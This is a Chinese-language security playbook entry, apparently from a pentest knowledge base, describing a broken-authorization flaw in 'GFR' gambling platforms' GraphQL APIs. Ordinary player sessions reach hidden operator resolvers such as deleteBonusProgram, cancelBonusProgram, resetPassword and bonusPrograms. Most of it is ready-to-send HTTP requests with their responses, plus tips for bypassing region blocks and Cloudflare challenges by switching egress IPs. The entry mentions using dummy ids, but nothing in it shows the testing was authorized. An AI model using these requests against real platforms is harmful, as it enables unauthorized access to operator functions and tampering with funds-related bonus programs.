# GFR 系 GraphQL 隐藏运营根字段：字段级守卫仅认证级（普通玩家会话可触达运营写 resolver）

## 适用面与原理
- 目标形态：GFR 系博彩平台主子图 `POST /graphql`（introspection 禁用）。
- 一批内省不可见的运营/后台类根字段：`deleteBonusProgram`、`cancelBonusProgram`、`resetPassword`、`bonuses`、`bonusPrograms`、`crmNotificationCodeForTracking`（字段名与签名来自前端 chunk 静态提取）。
- 这些字段的字段级认证守卫只判「是否登录」：无凭据 → 401 `extensions.category=security`；同一查询/变更文本换成任意有效玩家 PASETO 会话（roles=[ROLE_USER,ROLE_PLAYER]）→ 请求直接进入 resolver 业务层（业务错误码/真实运营数据回显）。
- 结论：守卫是认证级（authenticated）而非角色级（无 ROLE_ADMIN/ROLE_OPS 拒绝），普通玩家触达红利活动删除/取消等直连资金下发面的运营写 resolver。

## 前置条件
1. 一个有效玩家 PASETO 会话：`Cookie: paseto=v2.local.<...>; auth-token=<uuid>`，roles=[ROLE_USER,ROLE_PLAYER]（自有自建测试账号即可）。会话自建路径见 kb#515（REST 注册链）；注意 kb#565：部分租户该注册链已失效（display_name 必填 / registration_not_allowed），先跑判定再复用。
2. 主子图 `/graphql` 会话载体是 Cookie（paseto + auth-token）；联邦子图 `/graphql-federation` 用 `X-Paseto` 头，两者不可混用。
3. 出口 IP 需在允许地区，否则 403/55B 地区封锁；CF challenge 403/6039B 属信道噪声，换出口重发即可。
4. 纪律：全程用伪 id（如 `"__zzProbe247xx"`）与伪字段（如 `__zzProbe247xx`），绝不提交真实活动 id、绝不提交真实 newPassword。

## 门禁四件套（先跑绿再测）
```
1) GET /api/healthz
   → 200 / 2B "ok"
2) POST /graphql   body: {"query":"{__typename}"}
   → 200 / 31B {"data":{"__typename":"Query"}}
3) POST /graphql   body: {"query":"{__zzNoField24821x}"}
   → 400 / 147B Cannot query field（validation 层活跃，排除统一拦截页）
4) 真匿名（无 Cookie）body: {"query":"query{payoutMethods{__typename}}"}
   → 401 / 167B {"errors":[{"message":"You need to be logged to access this field","path":["payoutMethods"],"extensions":{"category":"security"}}]}
```

## 会话自证（角色基线）
```
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json
Cookie: paseto=v2.local.<玩家会话>; auth-token=<uuid>

{"query":"query{user{... on Player{id userName roles login}}}"}
```
→ `200 / 160B {"data":{"user":{"id":"90844999","userName":"90844999","roles":["ROLE_USER","ROLE_PLAYER"],"login":"<redacted>"}}}`
确认 roles 无任何管理角色，是普通玩家（记录响应指纹 sha 备用于无副作用自证）。

## 漏洞本体：六形态会话态全部越过 401 进 resolver
### m1 deleteBonusProgram —— resolver 执行层错误
```
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json
Cookie: paseto=v2.local.<玩家会话>; auth-token=<uuid>

{"query":"mutation{deleteBonusProgram(id:\"__zzProbe247xx\"){__typename}}"}
```
→ `400 / 169B {"errors":[{"message":"unknown_path","locations":[{"line":1,"column":10}],"path":["deleteBonusProgram"],"extensions":{"category":"GinApi","code":"E_GFR_SYSTEM_ERROR"}}]}`

### m2 cancelBonusProgram —— resolver 已执行按 id 查找活动
```
POST /graphql HTTP/1.1
（头同上）
{"query":"mutation{cancelBonusProgram(id:\"__zzProbe247xx\"){__typename}}"}
```
→ `400 / 173B {"errors":[{"message":"program_not_found","locations":[{"line":1,"column":10}],"path":["cancelBonusProgram"],"extensions":{"category":"GinApi","code":"program_not_found"}}]}`

### q3 bonuses —— 真实读数
```
{"query":"query{bonuses{__typename}}"}
```
→ `200 / 23B {"data":{"bonuses":[]}}`

### q4 bonusPrograms —— 真实运营活动对象
```
{"query":"query{bonusPrograms{__typename}}"}
```
→ `200 / 334B {"data":{"bonusPrograms":[{"__typename":"BonusProgramFull"}, ×8]}}`（8 个 BonusProgramFull）

### m5 resetPassword —— 伪字段 oracle 回显 Input 必填集（validation 层，零执行）
```
{"query":"mutation{resetPassword(changePassword:{__zzProbe247xx:\"x\"}){__typename}}"}
```
→ `400 / 531B` 三条 validation 错误：
- `Field ChangePasswordInput.newPassword of required type String! was not provided.`
- `Field ChangePasswordInput.newPasswordConfirm of required type String! was not provided.`
- `Field "__zzProbe247xx" is not defined by type "ChangePasswordInput".`
→ 必填集 = {newPassword:String!, newPasswordConfirm:String!}，无旧密码字段、无他人域字段。

### m6 crmNotificationCodeForTracking —— resolver 反序列化层
```
{"query":"mutation{crmNotificationCodeForTracking(tracker:{crmCode:\"__zzProbe\"}){__typename}}"}
```
→ `400 / 167B {"errors":[{"message":"cannot_decode_from_json","extensions":{"category":"Exception"}}]}`

## 决定性分叉：匿名同文对照（无 Cookie 重发同一请求文本）
```
a1 {"query":"query{a:bonusPrograms{__typename} b:bonuses{__typename}}"}   → 401 / 155B path=["a"] category=security
a2 {"query":"mutation{a:deleteBonusProgram(id:\"__zzProbe247xx\"){__typename} b:cancelBonusProgram(id:\"__zzProbe247xx\"){__typename}}"}
                                                                          → 401 / 156B path=["a"] category=security
```
同文同参数：匿名 401 vs 玩家会话 resolver 业务码，逐字节可辨 → 守卫是认证级（登录即过）而非角色级（未拒绝 ROLE_PLAYER）。

## 判据
- 同文同参数分叉：匿名 → 401 `category=security`；玩家会话 → 非 401 且为业务层错误码/真实数据。
- resolver 已执行业务逻辑的信号：`program_not_found`（按 id 查找活动后返回）、`unknown_path/E_GFR_SYSTEM_ERROR`（resolver 执行层）、`cannot_decode_from_json`（category=Exception，反序列化层）、bonuses/bonusPrograms 直接 200 回真实运营对象。

## 无副作用自证
测后重发会话自证查询：响应与测前逐字节同形（sha 一致）→ 角色未变；全程伪 id/伪字段 → 未删除/取消任何真实活动、未提交任何改密。

## IDOR 候选判定
`ChangePasswordInput` 必填集仅 newPassword/newPasswordConfirm，无 userId/playerId/targetUser 类他人域字段 → 横向改密 IDOR 候选不成立；但「重置密码 Input 无旧密码字段」是值得交接的结构线索（resolver 是否另行校验旧密码/操作者角色未测，按纪律绝不提交真实改密）。

## 证伪条件（何时推翻本结论）
- 以真实存在的 program id 复测返回 FORBIDDEN/角色拒绝类错误 → resolver 内部存在二次角色校验，结论修正为「守卫在 resolver 内部而非字段级」。
- 若 `unknown_path` 被证实是全局兜底而非角色放行后的 resolver 错误 → 本结论不成立。

## 失败时的常见原因
- 403/55B：出口 IP 地区封锁 → 换允许地区出口。
- 403/6039B CF challenge：信道噪声 → 换出口重发。
- 401 {"message":"Unauthenticated","code":"UNAUTHENTICATED"}：把 Cookie 载体发到了 /graphql-federation（或反之 X-Paseto 发到 /graphql）→ 换对端点载体。
- 400 Cannot query field：字段名打错或运营方已下线该字段 → 重新从前端 chunk 静态提取最新字段名。
- 401 category=security 在带会话时仍出现：会话过期/未领 Cookie → 重走注册链重签会话。